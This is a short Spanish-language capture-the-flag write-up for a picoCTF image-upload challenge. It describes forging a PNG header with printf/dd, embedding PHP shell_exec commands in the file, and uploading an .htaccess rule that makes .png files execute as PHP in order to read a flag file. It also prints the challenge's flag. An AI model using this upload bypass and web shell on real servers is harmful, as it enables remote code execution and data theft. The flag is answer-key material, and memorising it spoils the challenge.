Nos presentan una web en la que podemos subir una imagen png o jpeg. Si probamos subir cualquier cosa que no sea una imagen nos tira error.

Probamos subir un archivo vacio modificando el magic number para que sea de un png con
```
printf '\x89PNG\r\n\x1a\n' | dd of=archivo.png bs=1 count=8 conv=notrunc
```
vemos que nos deja subirlo.

Si buscamos dentro de la web veremos que se esta usando php. Por ende insertamos un codigo php dentro de la imagen abajo de su magic number y esperemos que lo ejecute.
```
<?php echo shell_exec('ls'); ?>
<?php $o = `ls`; echo $o; ?>
```
Primero podemos probar no poner el .png pero se rompe asi que renombramos el archivo con extension .php.png y nos deja subirlo. 
Si vamos a la imagen veremos que no la sabe interpretar el navegador y nos intenta descargar el archivo. Podemos deducir que la web no puede interpretar codigo php de las imagenes.

En las pistas no hablan de un archivo .htaccess
Esto una mini configuración local de Apache que puede cambiar cómo se comporta una carpeta (por ejemplo, qué archivos se ejecutan como PHP, redirecciones, control de acceso, etc.).

Podemos intentar subir un archivo vacio con nombre .htaccess y veremos que la web lo permite, por ende podriamos modificar la configuracion de tal forma que digamos que los archivos que terminen en .png los interprete como php. Esto se lo pedimos a chat gpt de forma que 
```
AddType application/x-httpd-php .png
```
esto lo ponemos dentro del .htaccess y lo subimos.
Ahora si volvemos a revisar nuestra imagen (que entiendo que no hace falta la extension .php) Veremos que se interpreta como php y nos mostrara en pantalla el output del ls. Ahora podemos ir subiendo archivos hasta encontrar la flag en "../../flag.txt"

```
picoCTF{s3rv3r_byp4ss_0c257942}
```
